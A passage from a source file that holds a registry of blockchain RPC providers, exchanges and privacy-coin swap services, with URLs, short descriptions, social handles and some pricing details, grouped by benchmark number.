      "Kava Labs' official public EVM RPC (evm.kava.io) for the Cosmos SDK Layer 1 with native EVM execution (chain 2222). Standard EVM JSON-RPC, keyless, rate-limited per IP.",
    twitter: "@kava_platform",
  },
  "zora-official": {
    url: "https://zora.co",
    description:
      "Zora Network's official public RPC (rpc.zora.energy) for the OP Stack rollup dedicated to NFT minting and creative media on-chain (chain 7777777). Standard EVM JSON-RPC, keyless, rate-limited per IP.",
    twitter: "@ourzora",
  },
  "abstract-official": {
    url: "https://abs.xyz",
    description:
      "Abstract Foundation's official public RPC (api.mainnet.abs.xyz) for the ZK Stack validium L2 dedicated to consumer applications and NFTs (chain 2741). Standard EVM JSON-RPC, keyless, rate-limited per IP.",
    twitter: "@abstractchain",
  },
  "apechain-official": {
    url: "https://apechain.com",
    description:
      "ApeChain's official public RPC (rpc.apechain.com/http) for the Arbitrum Orbit L3 operated by Yuga Labs / ApeDAO, APE gas token (chain 33139). Standard EVM JSON-RPC, keyless, rate-limited per IP.",
    twitter: "@apecoin",
  },
  "lisk-official": {
    url: "https://lisk.com",
    description:
      "Lisk's official public RPC (rpc.api.lisk.com) for the OP Stack L2 focused on emerging-market Web3 adoption (chain 1135). Standard EVM JSON-RPC, keyless, rate-limited per IP.",
    twitter: "@LiskHQ",
  },
  sentio: {
    url: "https://app.sentio.xyz",
    description:
      "Sentio is a blockchain data and RPC infrastructure provider. Their public RPC node (swell-mainnet.rpc.sentio.xyz) supports Swellchain (chain 1923) without an API key.",
    twitter: "@sentioxyz",
  },
  altlayer: {
    url: "https://altlayer.io",
    description:
      "AltLayer is a restaked rollup infrastructure provider offering managed RPC nodes for OP Stack and Arbitrum chains. Their public endpoint (cyber.alt.technology) supports Cyber Network (chain 7560) without an API key.",
    twitter: "@alt_layer",
  },
  "cyber-official": {
    url: "https://cyber.co",
    description:
      "Cyber Network's official public RPC (rpc.cyber.co) for the OP Stack L2 dedicated to SocialFi and Web3 social graphs (chain 7560). Standard EVM JSON-RPC, keyless, rate-limited per IP.",
    twitter: "@cyberconnecthq",
  },
  "rootstock-official": {
    url: "https://rootstock.io",
    description:
      "Rootstock Foundation's official public RPC (public-node.rsk.co) for the Bitcoin sidechain with EVM smart contracts and merge-mining security (chain 30). Standard EVM JSON-RPC, keyless, rate-limited per IP.",
    twitter: "@rootstock_io",
  },
  "metis-official": {
    url: "https://metis.io",
    description:
      "Metis's official Andromeda public RPC (andromeda.metis.io) for the optimistic rollup with a decentralized sequencer network and METIS gas token (chain 1088). Standard EVM JSON-RPC, keyless, rate-limited per IP.",
    twitter: "@MetisL2",
  },
  "manta-official": {
    url: "https://manta.network",
    description:
      "Manta Network's official Pacific public RPC (pacific-rpc.manta.network/http) for the OP Stack L2 built on Celestia DA, optimised for zero-knowledge applications (chain 169). Standard EVM JSON-RPC, keyless, rate-limited per IP.",
    twitter: "@MantaNetwork",
  },
  "story-official": {
    url: "https://www.story.foundation",
    description:
      "Story Foundation's official public RPC (mainnet.storyrpc.io) for the purpose-built IP blockchain with EVM execution and CometBFT consensus, IP gas token (chain 1514). Standard EVM JSON-RPC, keyless, rate-limited per IP.",
    twitter: "@StoryProtocol",
  },
  "morph-official": {
    url: "https://morphl2.io",
    description:
      "Morph's official public RPC (rpc.morphl2.io) for the ZK Rollup L2 combining optimistic execution with ZK proof settlement and a Decentralized Sequencer Network (chain 2818). Standard EVM JSON-RPC, keyless, rate-limited per IP.",
    twitter: "@Morphl2",
  },
  "moonriver-official": {
    url: "https://moonbeam.network/moonriver",
    description:
      "Moonbeam Foundation's official public RPC (rpc.api.moonriver.moonbeam.network) for Moonriver, the Kusama parachain with full EVM compatibility and MOVR gas token (chain 1285). Standard EVM JSON-RPC, keyless, rate-limited per IP.",
    twitter: "@MoonriverNW",
  },
  "hemi-official": {
    url: "https://hemi.xyz",
    description:
      "Hemi Labs' official public RPC (rpc.hemi.network/rpc) for the Bitcoin+Ethereum hybrid L2 with dual-VM architecture running both EVM and Bitcoin script (chain 43111). Standard EVM JSON-RPC, keyless, rate-limited per IP.",
    twitter: "@hemi_xyz",
  },
  "bob-official": {
    url: "https://gobob.xyz",
    description:
      "BOB's official public RPC (rpc.gobob.xyz) for the Build on Bitcoin OP Stack hybrid L2 bridging BTC and ETH with native BTC collateral support (chain 60808). Standard EVM JSON-RPC, keyless, rate-limited per IP.",
    twitter: "@gobob_xyz",
  },
  "polygon-zkevm-official": {
    url: "https://polygon.technology/polygon-zkevm",
    description:
      "Polygon Foundation's official public RPC (zkevm-rpc.com) for Polygon zkEVM (chain 1101), the ZK rollup L2 settling on Ethereum. Standard EVM JSON-RPC, keyless, rate-limited per IP.",
    twitter: "@0xPolygon",
  },
  "xlayer-official": {
    url: "https://www.okx.com/xlayer",
    description:
      "OKX's official public RPC (rpc.xlayer.tech) for X Layer (chain 196), the ZK-powered L2 built with Polygon CDK and operated by OKX. Standard EVM JSON-RPC, keyless, rate-limited per IP.",
    twitter: "@XLayerOfficial",
  },
  "flare-official": {
    url: "https://flare.network",
    description:
      "Flare Foundation's official public RPC (flare-api.flare.network/ext/bc/C/rpc) for Flare mainnet (chain 14), the EVM-compatible L1 with enshrined oracles (FTSOv2, FDC). Standard EVM JSON-RPC, keyless, rate-limited per IP.",
    twitter: "@FlareNetworks",
  },
  "core-official": {
    url: "https://coredao.org",
    description:
      "Core DAO's official public RPC (rpc.coredao.org) for Core Chain mainnet (chain 1116), the Bitcoin-aligned EVM L1 using Satoshi Plus consensus. Standard EVM JSON-RPC, keyless, rate-limited per IP.",
    twitter: "@Coredao_Org",
  },
  "fuse-official": {
    url: "https://fuse.io",
    description:
      "Fuse Foundation's official public RPC (rpc.fuse.io) for Fuse Network mainnet (chain 122), the community-owned EVM chain built for business payments and consumer DeFi. Standard EVM JSON-RPC, keyless, rate-limited per IP.",
    twitter: "@fuse_network",
  },
  unitedbloc: {
    url: "https://unitedbloc.com",
    description:
      "UnitedBloc is a community validator and RPC node operator running public infrastructure for Moonbeam and Moonriver. Their keyless endpoint (moonriver.unitedbloc.com) supports Moonriver (chain 1285) without an API key.",
    twitter: "@unitedbloc",
  },
  glif: {
    url: "https://glif.io",
    description:
      "Glif is a community-operated Filecoin node infrastructure provider. Their public endpoint (api.node.glif.io/rpc/v1) is the canonical keyless FEVM gateway for Filecoin mainnet (chain 314).",
    twitter: "@glifio",
  },
  "canto-official": {
    url: "https://canto.io",
    description:
      "Plex-operated public RPC (canto.gravitychain.io) for Canto mainnet (chain 7700), the permissionless EVM L1 with free public DeFi infrastructure. Standard EVM JSON-RPC, keyless, rate-limited per IP.",
    twitter: "@CantoPublic",
  },
  "aurora-official": {
    url: "https://aurora.dev",
    description:
      "Aurora Labs-operated public RPC (mainnet.aurora.dev) for Aurora mainnet (chain 1313161554), the EVM runtime on NEAR Protocol. Standard EVM JSON-RPC, keyless.",
    twitter: "@auroraisnear",
  },
  "bitlayer-official": {
    url: "https://www.bitlayer.org",
    description:
      "Bitlayer Labs-operated public RPC (rpc.bitlayer.org) for Bitlayer mainnet (chain 200901), the first EVM-compatible Bitcoin L2 using BitVM. Standard EVM JSON-RPC, keyless, rate-limited per IP.",
    twitter: "@BitlayerLabs",
  },
  "b2-official": {
    url: "https://www.bsquared.network",
    description:
      "B² Network team-operated public RPC (rpc.bsquared.network) for B² Network mainnet (chain 223), a Bitcoin L2 combining ZK proof verification with Rollup+Restaking. Standard EVM JSON-RPC, keyless.",
    twitter: "@BSquaredNetwork",
  },
  gateway: {
    url: "https://gateway.fm",
    description:
      "Gateway.fm operates decentralized RPC infrastructure across multiple chains including Stellar Soroban. Public no-key endpoint with generous free tier, routing through a distributed node network.",
    twitter: "@gateway_eth",
  },
  sorobanrpc: {
    url: "https://sorobanrpc.com",
    description:
      "Community-operated free public Soroban RPC endpoint dedicated to the Stellar smart contract platform. No API key required; maintained for open developer access to Soroban RPC.",
  },
  lightsail: {
    url: "https://quasar.lightsail.network",
    description:
      "Lightsail Network operates Quasar, a multi-endpoint Stellar infrastructure suite offering a public no-key Soroban RPC (rpc.lightsail.network) and a full archive RPC (archive-rpc.lightsail.network) for Stellar mainnet.",
    twitter: "@lightsailnet",
  },

  // ─── Sui providers (bench 211) ───
  fullnode: {
    url: "https://sui.io",
    description:
      "Official Mysten Labs public Sui fullnode. No API key required; operated by Mysten Labs (the core Sui developer) as the canonical reference endpoint for the Sui mainnet.",
    twitter: "@SuiNetwork",
  },
  blockvision: {
    url: "https://blockvision.org",
    description:
      "BlockVision provides high-throughput node infrastructure and data APIs for Sui and other chains. The public mainnet endpoint requires no API key and supports the full Sui JSON-RPC surface.",
    twitter: "@BlockVision_io",
  },
  suiet: {
    url: "https://suiet.app",
    description:
      "Suiet is an open-source Sui wallet that operates a public Sui mainnet RPC as a community service. No API key required; endpoint is shared with the Suiet wallet's own backend.",
    twitter: "@suiet_wallet",
  },

  // ─── Aptos providers (bench 212) ───
  aptoslabs: {
    url: "https://aptoslabs.com",
    description:
      "Official Aptos Labs public mainnet node at api.mainnet.aptoslabs.com. No API key required; the canonical reference endpoint maintained by the Aptos Foundation and Aptos Labs.",
    twitter: "@AptosLabs",
  },
  "aptos-fullnode": {
    url: "https://aptoslabs.com",
    description:
      "Aptos Labs fullnode endpoint at fullnode.mainnet.aptoslabs.com. No API key required; a second publicly accessible REST endpoint maintained by Aptos Labs alongside the primary API node.",
    twitter: "@AptosLabs",
    parent: "aptoslabs",
  },
  nodereal: {
    url: "https://nodereal.io",
    description:
      "NodeReal is an enterprise-grade blockchain node provider supporting Aptos and other chains. Offers a public tier with no API key required and paid tiers for higher throughput.",
    twitter: "@NodeReal_",
  },

  // ─── XRP Ledger providers (bench 213) ───
  ripple: {
    url: "https://ripple.com",
    description:
      "Ripple operates public XRP Ledger mainnet nodes (s1.ripple.com, s2.ripple.com) as a community service. No API key required; s1 is a stock ledger node and s2 retains full history.",
    twitter: "@Ripple",
  },
  "xrpl-labs": {
    url: "https://xrpl.org",
    description:
      "XRPL Labs operates the community cluster at xrplcluster.com, a load-balanced set of XRPL Foundation nodes available to developers without any API key. Supports the full XRPL JSON-RPC API.",
    twitter: "@XRPLabs",
  },

  // ─── Algorand providers (bench 214) ───
  algonode: {
    url: "https://nodely.io",
    description:
      "AlgoNode is a community-operated free Algorand mainnet node (mainnet-api.algonode.cloud). No API key required; provides both algod (API) and indexer endpoints for the Algorand ecosystem.",
    twitter: "@algonode_io",
  },
  nodely: {
    url: "https://nodely.io",
    description:
      "Nodely (formerly AlgoExplorer by Randlabs) is a professional Algorand infrastructure provider offering a free public algod API tier at mainnet-api.4160.nodely.dev with no API key required.",
    twitter: "@nodely_io",
  },

  // ─── Gram/TON providers (bench 215) ───
  toncenter: {
    url: "https://toncenter.com",
    description:
      "TON Center provides the official HTTP API v2 for the TON/Gram blockchain, operated by the TON Foundation. Keyless access is available at 1 request per second; higher rates require an API key.",
    twitter: "@toncenter",
  },
  "lukso-official": {
    url: "https://lukso.network",
    description:
      "The LUKSO Foundation's official mainnet RPC endpoint for the LUKSO EVM chain (chain ID 42), served with no API key.",
    twitter: "@lukso_io",
  },
  rpcnode: {
    url: "https://rpcnode.dev",
    description:
      "Multi-chain RPC provider with keyless public endpoints on 20 mainnets (EVM chains, Solana, Bitcoin, Tron, TON, Sui, Aptos and more), rate-limited to 5 requests per second per IP, plus key-based paid plans.",
    docs: "https://docs.rpcnode.dev/getting-started",
    chains: ["ethereum", "bnb", "avalanche", "monad", "arc", "solana", "bitcoin", "bitcoin-cash", "dogecoin", "aptos"],
    features: [
      "Keyless public endpoints, no sign-up",
      "20 mainnets, EVM and non-EVM",
      "5 requests per second per IP on the public tier",
      "Key-based paid plans for higher limits",
    ],
  },
  nownodes: {
    url: "https://nownodes.io",
    description:
      "Multi-chain node provider covering 110+ blockchains. Key-based REST and WebSocket RPC plus block explorers, with keyless public endpoints on a handful of chains (Ethereum, BNB, Bitcoin) rate-limited to 5 requests per second.",
    twitter: "@NOWNodes",
    docs: "https://docs.nownodes.io",
    chains: ["ethereum", "bnb", "bitcoin", "litecoin", "dogecoin", "gram", "xrp", "tron"],
    features: [
      "110+ chains via a single API key",
      "REST and WebSocket JSON-RPC endpoints",
      "Block explorers for major UTXO chains",
      "Keyless public endpoints on Ethereum, BNB and Bitcoin (5 RPS)",
      "Free trial tier, then usage-based paid plans",
    ],
    pricing:
      "Free trial key, then paid plans by request volume. Public no-key endpoints exist on select chains at 5 requests per second.",
  },
  tatum: {
    url: "https://tatum.io",
    description:
      "Tatum is a multi-chain RPC gateway supporting TON, Algorand and 30+ blockchains. Provides a public no-key endpoint for basic queries.",
    twitter: "@TatumIO",
  },
  uniblock: {
    url: "https://uniblock.dev",
    description:
      "Uniblock is a multi-chain RPC aggregator providing unified access to TON and other blockchains via a public JSON-RPC endpoint, no API key required.",
    twitter: "@UniblockDev",
  },
  // ─── NEAR Protocol providers (bench 216) ─────────────────────────
  "near-org": {
    url: "https://near.org",
    description:
      "Official NEAR Foundation public mainnet RPC endpoint (rpc.mainnet.near.org). Provides JSON-RPC access to the NEAR Protocol without an API key.",
    twitter: "@NEARProtocol",
  },
  fastnear: {
    url: "https://fastnear.com",
    description:
      "FastNEAR is a high-performance NEAR Protocol RPC service offering a free public tier at free.rpc.fastnear.com, no API key required.",
    twitter: "@fastnear",
  },
  // ─── Flow providers (bench 217) ──────────────────────────────────
  onflow: {
    url: "https://flow.com",
    description:
      "Flow Foundation official public REST access node (rest-mainnet.onflow.org). Provides the Cadence REST API for block queries without an API key.",
    twitter: "@flow_blockchain",
  },
  "flow-access": {
    url: "https://flow.com",
    description:
      "Flow Foundation public access node (access.mainnet.nodes.onflow.org) exposing the Cadence REST API for sealed block queries, no API key required.",
    twitter: "@flow_blockchain",
    parent: "onflow",
  },
  // ─── Hedera providers (bench 218) ────────────────────────────────
  hashio: {
    url: "https://hashgraph.com",
    description:
      "Hashio is a free public EVM-compatible JSON-RPC gateway for Hedera Hashgraph, operated by Swirlds Labs. No API key required; supports standard Ethereum JSON-RPC 2.0 methods.",
    twitter: "@SwirldsLabs",
  },
  // ─── CKB providers (bench 219) ───────────────────────────────────
  "ckb-dev": {
    url: "https://nervos.org",
    description:
      "Nervos Foundation official CKB mainnet public RPC node (mainnet.ckb.dev/rpc). Provides JSON-RPC access to the Nervos CKB Layer 1 without an API key.",
    twitter: "@NervosNetwork",
  },
  ckbapp: {
    description:
      "CKBapp community-operated Nervos CKB mainnet public RPC node (mainnet.ckbapp.dev/rpc). Provides JSON-RPC access without an API key.",
  },
  // ─── MultiversX providers (bench 220) ────────────────────────────
  "mvx-gateway": {
    url: "https://multiversx.com",
    description:
      "MultiversX Foundation official gateway node (gateway.multiversx.com). Provides public REST API access to MultiversX blockchain data including metachain network status, no API key required.",
    twitter: "@MultiversX",
  },
  "mvx-api": {
    url: "https://api.multiversx.com",
    description:
      "MultiversX Foundation official API service (api.multiversx.com). Exposes REST endpoints including network status for indexer and gateway queries without an API key.",
    twitter: "@MultiversX",
    parent: "mvx-gateway",
  },
  // ─── NEO N3 providers (bench 221) ────────────────────────────────
  nspcc: {
    url: "https://nspcc.io",
    description:
      "NSPCC (Russian National Crypto Standard Committee) operates a public NEO N3 mainnet RPC node at rpc10.n3.nspcc.ru:10331. No API key required.",
  },
  ngd: {
    url: "https://neo.org",
    description:
      "Neo Global Development (NGD) operates public NEO N3 mainnet seed nodes (n3seed1.ngd.network:10332). No API key required.",
    twitter: "@Neo_Blockchain",
  },
  ngd2: {
    url: "https://neo.org",
    description:
      "Neo Global Development (NGD) seed node 2 (n3seed2.ngd.network:10332) for NEO N3 mainnet. No API key required.",
    twitter: "@Neo_Blockchain",
    parent: "ngd",
  },

  // ─── Tezos providers (bench 222) ──────────────────────────────
  ecadinfra: {
    url: "https://ecadinfra.com",
    description:
      "ECADinfra operates a public Tezos mainnet node (mainnet.ecadinfra.com). Provides the Tezos RPC API without an API key.",
  },
  tzbeta: {
    description:
      "TzBeta public Tezos mainnet RPC node (rpc.tzbeta.net). Free community-run Tezos RPC endpoint, no API key required.",
  },
  tzkt: {
    url: "https://tzkt.io",
    description:
      "TzKT is a Tezos blockchain explorer and API by Baking Bad. Operates a public mainnet RPC node (rpc.tzkt.io/mainnet) in addition to its indexer API.",
    twitter: "@TzKT_io",
  },

  // ─── EOS providers (bench 223) ────────────────────────────────
  greymass: {
    url: "https://greymass.com",
    description:
      "Greymass is a block producer and tooling developer for Antelope-based chains (EOS, WAX). Operates public API nodes for EOS and WAX mainnet, no API key required.",
    twitter: "@greymass",
  },
  eosnation: {
    url: "https://eosnation.io",
    description:
      "EOS Nation is a block producer for EOS. Operates a public EOS mainnet API node (eos.api.eosnation.io), no API key required.",
    twitter: "@EOS_Nation",
  },
  alohaeos: {
    url: "https://www.alohablocks.com",
    description:
      "Aloha EOS is a block producer for EOS. Operates a public EOS mainnet API node (api.main.alohaeos.com), no API key required.",
    twitter: "@AlohaEOS",
  },

  // ─── VeChain providers (bench 224) ────────────────────────────
  "vechain-foundation": {
    url: "https://vechain.org",
    description:
      "VeChain Foundation official public mainnet node (mainnet.vechain.org). Provides the VeChain RESTful API without an API key.",
    twitter: "@vechainofficial",
  },
  "vethor-node": {
    url: "https://vechain.org",
    description:
      "VeChain Foundation public node (vethor-node.vechain.com). An additional official mainnet endpoint exposing the VeChain REST API, no API key required.",
    twitter: "@vechainofficial",
    parent: "vechain-foundation",
  },
  "vechain-energy": {
    url: "https://vechain.energy",
    description:
      "VeChain.energy community infrastructure for VeChain. Operates a public mainnet node (node-mainnet.vechain.energy) with the VeChain REST API, no key required.",
    twitter: "@vechain_energy",
  },

  // ─── Waves providers (bench 225) ──────────────────────────────
  wavesnodes: {
    description:
      "Wavesnodes.com community-operated public Waves mainnet node (nodes.wavesnodes.com). Provides the Waves REST API without an API key.",
  },
  "wx-network": {
    url: "https://wx.network",
    description:
      "WX Network (formerly Waves Exchange) operates a public Waves mainnet node (nodes.wx.network) exposing the Waves REST API, no API key required.",
    twitter: "@wxnetworkio",
  },
  "waves-exchange": {
    url: "https://waves.exchange",
    description:
      "Waves Exchange public mainnet node (nodes.wavesnodes.com). Community Waves node operated by the exchange, no API key required.",
    parent: "wx-network",
  },

  // ─── WAX providers (bench 226) ────────────────────────────────
  eosusa: {
    url: "https://eosusa.io",
    description:
      "EOSUSA is a block producer operating on multiple Antelope chains. Provides a public WAX mainnet API node (wax.eosusa.io), no API key required.",
    twitter: "@eosusa_io",
  },
  waxsweden: {
    url: "https://waxsweden.org",
    description:
      "WAX Sweden is a WAX guild (block producer). Operates a public WAX mainnet API node (wax.eu.eosamsterdam.net), no API key required.",
    twitter: "@waxsweden",
  },

  // ─── Neon EVM providers (bench 227) ───────────────────────────
  "neon-p2p": {
    url: "https://p2p.org",
    description:
      "P2P.org operates a public Neon EVM mainnet proxy (neon-proxy-mainnet.solana.p2p.org). Provides a standard EVM JSON-RPC interface for Neon EVM, no API key required.",
    twitter: "@p2pvalidator",
  },
  everstake: {
    url: "https://everstake.com",
    description:
      "Everstake is a staking provider that also runs public RPC infrastructure. Operates a public Neon EVM mainnet node (neon-mainnet.everstake.one), no API key required.",
    twitter: "@everstake_pool",
  },

  // ─── Merlin Chain providers (bench 228) ───────────────────────
  "merlin-official": {
    url: "https://merlinchain.io",
    description:
      "Merlin Chain official public EVM RPC node (rpc.merlinchain.io). Provides standard Ethereum JSON-RPC for the Merlin Chain Bitcoin L2, no API key required.",
    twitter: "@MerlinLayer2",
  },
  blockpi: {
    url: "https://blockpi.io",
    description:
      "BlockPI multi-chain RPC provider offering public keyless endpoints across many EVM chains. Merlin Chain public endpoint: merlin.blockpi.network/v1/rpc/public.",
    twitter: "@RealBlockPI",
  },

  // ─── RPC pricing cohort (bench 282) ───────────────────────────
  getblock: {
    url: "https://getblock.io",
    description:
      "Multi-chain RPC provider covering 130+ networks, billed in Compute Units. Keyed JSON-RPC runs on shared nodes with the serving region selectable between New York, Frankfurt and Singapore. Cost is a chain multiplier times a method multiplier, with archive priced from an independent column rather than as a fixed surcharge.",
    twitter: "@getblockio",
    pricing:
      "Free tier 50,000 CU per day. Paid plans $49 to $699/mo with 20% off annually, Enterprise from $999; dedicated nodes from $1,000/mo. The chain multiplier spans 10 to 300, so the same plan costs a different amount per chain.",
    docs: "https://getblock.io/docs/",
  },
  syndica: {
    url: "https://syndica.io",
    description:
      "Solana infrastructure provider. Bills flat per RPC call with no per-method weighting, plus a separate data-transfer meter; a configuration is sized by both monthly requests and sustained requests per second.",
    chains: ["Solana"],
    pricing:
      "Self-serve plan pages are gone; the surviving enterprise calculator prices a configuration from requests per month and RPS. Free tier 10M requests/mo.",
  },
  triton: {
    url: "https://triton.one",
    description:
      "Solana RPC and bare-metal node operator. One of the few providers that publishes a straight per-call price with no credit weighting.",
    twitter: "@triton_one",
    chains: ["Solana", "Monad", "Sui"],
    pricing:
      "$10.00 per million calls plus $0.08/GB egress; DAS $50/million; Hydrant archive adds $10/million. No free tier, and a $125 prepaid deposit over 12 months.",
    docs: "https://docs.triton.one",
  },
  "coinbase-cdp": {
    url: "https://www.coinbase.com/developer-platform",
    description:
      "Coinbase Developer Platform. Its Node product bills weighted Billing Units per method on Base only; its non-custodial wallets bill per wallet operation.",
    twitter: "@CoinbaseDev",
    chains: ["Base"],
    pricing:
      "10M Billing Units per month free, then $0.50 per million BU. A standard call is 30 BU, eth_getLogs 100, debug and trace 500. A card has been required since January 2026.",
    docs: "https://docs.cdp.coinbase.com/node/",
  },

  // ─── Viction providers (bench 229) ────────────────────────────
  "viction-official": {
    url: "https://viction.xyz",
    description:
      "Viction (formerly TomoChain) official public EVM RPC node (rpc.viction.xyz). Provides standard Ethereum JSON-RPC for the Viction L1, no API key required.",
    twitter: "@BuildOnViction",
  },
  "viction-rpc2": {
    url: "https://viction.xyz",
    description:
      "Viction secondary public EVM RPC node (rpc2.viction.xyz). Redundant endpoint operated by the Viction foundation, no API key required.",
    twitter: "@BuildOnViction",
  },

  // ─── ThunderCore providers (bench 230) ────────────────────────
  "thundercore-official": {
    url: "https://www.thundercore.com",
    description:
      "ThunderCore official public EVM RPC node (mainnet-rpc.thundercore.com). Provides standard Ethereum JSON-RPC for ThunderCore mainnet, no API key required.",
    twitter: "@ThunderProtocol",
  },
  thundertoken: {
    url: "https://www.thundercore.com",
    description:
      "ThunderToken public EVM RPC node (mainnet-rpc.thundertoken.net). Alternative keyless endpoint for ThunderCore mainnet operated by the ThunderToken project.",
    twitter: "@ThunderProtocol",
  },

  // ─── Tezos providers (bench 222) ────────────────────────────
  smartpy: {
    url: "https://smartpy.tezos.com",
    description:
      "SmartPy public Tezos mainnet RPC node (mainnet.smartpy.io). Open-source Tezos development toolkit; the public node is operated alongside their IDE and testing tools.",
    twitter: "@SmartPy_io",
  },
  tcinfra: {
    url: "https://tcinfra.net",
    description:
      "TCInfra RPC node provider for Tezos and Etherlink (prod.tcinfra.net/rpc/mainnet). Provides public keyless Tezos mainnet REST access with no API key required.",
  },

  // ─── Bitcoin Cash providers (bench 244) ──────────────────────
  bitcore: {
    url: "https://bitcore.io",
    description:
      "Bitcore is an open-source platform by Bitpay for building Bitcoin and Bitcoin Cash applications. Its public REST API exposes chain info, blocks and transactions for BCH mainnet without an API key.",
    twitter: "@BitPay",
  },
  biggestfan: {
    url: "https://rest1.biggestfan.net",
    description:
      "BiggestFan is a community-run public BCHN full node providing a keyless REST API for Bitcoin Cash mainnet. It exposes chain info via a getBlockchainInfo endpoint compatible with the standard Bitcoin RPC response shape.",
  },

  // ─── Zcash providers (bench 236) ─────────────────────────────
  blockchair: {
    url: "https://blockchair.com",
    description:
      "Blockchair is a multi-chain blockchain explorer and REST API supporting Bitcoin, Ethereum, Zcash and 40+ other chains. Provides public keyless access to chain stats, blocks and transactions.",
    twitter: "@Blockchair",
  },
  // ─── Privacy-coin routes (benches 320 and 321) ───────────────
  eigenwallet: {
    url: "https://eigenwallet.org",
    description:
      "Desktop wallet for Bitcoin to Monero atomic swaps, formerly UnstoppableSwap. Swaps run against independent makers listed in a public directory, with no account and no custodian.",
    github: "https://github.com/eigenwallet/core",
  },
  basicswap: {
    url: "https://basicswapdex.com",
    description:
      "Decentralized exchange for adaptor-signature atomic swaps between Bitcoin, Monero, Litecoin and other coins. Offers are broadcast peer to peer; there is no account and no protocol fee.",
    github: "https://github.com/basicswap/basicswap",
  },
  retoswap: {
    url: "https://retoswap.com",
    description:
      "A network of Haveno, the peer-to-peer Monero exchange. Trades are held in 2-of-3 multisig escrow with an arbitrator, against crypto or fiat, with no account.",
  },
  bitcoinvn: {
    url: "https://bitcoinvn.io",
    description:
      "Instant exchange with guest orders and a public quote API. Offers Zcash with a separate shielded method for deposits and payouts, next to transparent Zcash and Monero.",
  },
  changenow: {
    url: "https://changenow.io",
    description:
      "Instant exchange that swaps between hundreds of assets without an account outside the EU. Its terms make KYC mandatory for EU residents.",
  },
  wagyu: {
    url: "https://wagyu.xyz",
    description:
      "Swap router for Monero from Bitcoin, stablecoins and other chains, with an XMR bridge to Hyperliquid (HXMR). Quotes without an API key, no account.",
  },
  bitfinex: {
    url: "https://www.bitfinex.com",
    description:
      "Centralized exchange with spot order books for Monero and Zcash against USD and USDT. Account and identity verification required.",
  },
  whitebit: {
    url: "https://whitebit.com",
    description:
      "Centralized exchange with spot Monero and Zcash order books against USDT and USDC. Account and identity verification required.",
  },
  hitbtc: {
    url: "https://hitbtc.com",
    description:
      "Centralized exchange with spot Monero and Zcash order books against USDT and BTC. Zcash withdrawals go to transparent addresses only.",
  },
  gemini: {
    url: "https://www.gemini.com",
    description:
      "Centralized exchange listing Zcash against USD and USDC. It withdraws Zcash to shielded addresses and has accepted shielded deposits since November 2026.",
  },

  exolix: {
    url: "https://exolix.com",
    description:
      "Instant exchange with floating and fixed rates and no account, covering Monero among several hundred assets. Its public rate endpoint quotes any amount without a key.",
  },
  godex: {
    url: "https://godex.io",
    description:
      "Instant exchange with fixed-rate quotes and no account, covering Monero and transparent Zcash among several hundred assets.",
  },
  fixedfloat: {
    url: "https://ff.io",
    description:
      "Instant exchange (ff.io) with fixed and floating rates and no account. Publishes a public rate feed per pair; amount quotes need an API key.",
  },
  htx: {
    url: "https://www.htx.com",
    description:
      "Centralized exchange, formerly Huobi, with spot Monero and Zcash order books against USDT. Account and identity verification required.",
  },
  poloniex: {
    url: "https://poloniex.com",
    description:
      "Centralized exchange with spot Monero and Zcash order books against USDT. Account required.",
  },
  hxmr: {
    url: "https://wagyu.xyz",
    description:
      "Wagyu's Monero bridge token on Hyperliquid, launched 2026-11-22 after XMR1, backed by XMR in a 2-of-3 multisig vault with unnamed signers.",
  },
  xmr2: {
    description: "A Monero token on Hyperliquid deployed by Beluga. Issuer and backing not verified.",
  },
  xmrn: {
    url: "https://noiho.xyz",
    description: "A Monero token on Hyperliquid from noiho.xyz, with a thin book. Issuer and backing not verified.",
  },
  uzec: {
    url: "https://hyperunit.xyz",
    description:
      "Unit's Zcash token on Hyperliquid, minted against transparent ZEC held by Unit's guardians.",
  },

  zecblock: {
    url: "https://zecblock.com",
    description:
      "ZecBlock is a Zcash block explorer with a keyless public REST API for blocks, transactions, addresses, value pools and network stats, on mainnet and testnet.",
    docs: "https://zecblock.com/docs",
    github: "https://github.com/Kenbak/zecblock",
    twitter: "@zecblock",
    chains: ["zcash"],
  },

  // ─── Dogecoin providers (bench 235) ──────────────────────────
  blockcypher: {
    url: "https://blockcypher.com",
    description:
      "BlockCypher is a blockchain API platform supporting Bitcoin, Litecoin, Dogecoin and Ethereum. Provides a public REST API for chain info, transactions and addresses, no API key required for basic queries.",
    twitter: "@BlockCypher",
  },

  // ─── OKTC providers (bench 231) ───────────────────────────────
  "oktc-official": {
    url: "https://www.okx.com",
    description:
      "OKX Chain (OKTC) official public EVM RPC node (exchainrpc.okex.org). Provides standard Ethereum JSON-RPC for OKX Token Chain mainnet, no API key required.",
    twitter: "@OKXOfficial",
  },

  // ─── Litecoin providers (bench 246) ──────────────────────────
  litecoinspace: {
    url: "https://litecoinspace.org",
    description:
      "LitecoinSpace is a Litecoin block explorer built on the Esplora API. Exposes the current tip height at /api/blocks/tip/height as a plain integer, no API key required.",
  },

  // ─── Interlay providers (bench 249) ──────────────────────────
  "interlay-official": {
    url: "https://api.interlay.io/parachain",
    description:
      "Interlay official public Substrate RPC node (api.interlay.io/parachain). Provides a keyless Substrate JSON-RPC interface for the Interlay parachain on Polkadot.",
    twitter: "@InterlayHQ",
  },

  // ─── Acala providers (bench 248) ──────────────────────────
  "acala-rpc0": {
    url: "https://acala-rpc-0.aca-api.network",
    description:
      "Acala official public RPC node 0 (acala-rpc-0.aca-api.network). Keyless Substrate JSON-RPC interface for the Acala DeFi parachain on Polkadot.",
    twitter: "@AcalaNetwork",
  },
  "acala-rpc2": {
    url: "https://acala-rpc-2.aca-api.network",
    description:
      "Acala official public RPC node 2 (acala-rpc-2.aca-api.network). Keyless Substrate JSON-RPC interface for the Acala DeFi parachain on Polkadot.",
    twitter: "@AcalaNetwork",
  },

  // ─── Chihuahua providers (bench 250) ─────────────────────────────────
  "chihuahua-official": {
    url: "https://rpc.chihuahua.wtf",
    description:
      "Chihuahua official public Tendermint RPC node. Keyless endpoint for the Chihuahua Cosmos SDK chain.",
    twitter: "@ChihuahuaChain",
  },
  validatus: {
    url: "https://github.com/validatus",
    description:
      "Validatus public Cosmos RPC infrastructure. Provides keyless Tendermint RPC endpoints for multiple Cosmos SDK chains.",
  },

  // ─── Cosmos Directory (shared across benches 251-252) ────────────────
  "cosmos-directory": {
    url: "https://cosmos.directory",
    description:
      "Cosmos Directory public RPC proxy. Aggregates Tendermint RPC endpoints across the Cosmos ecosystem, no API key required.",
  },

  // ─── Fetch.ai providers (bench 252) ──────────────────────────────────
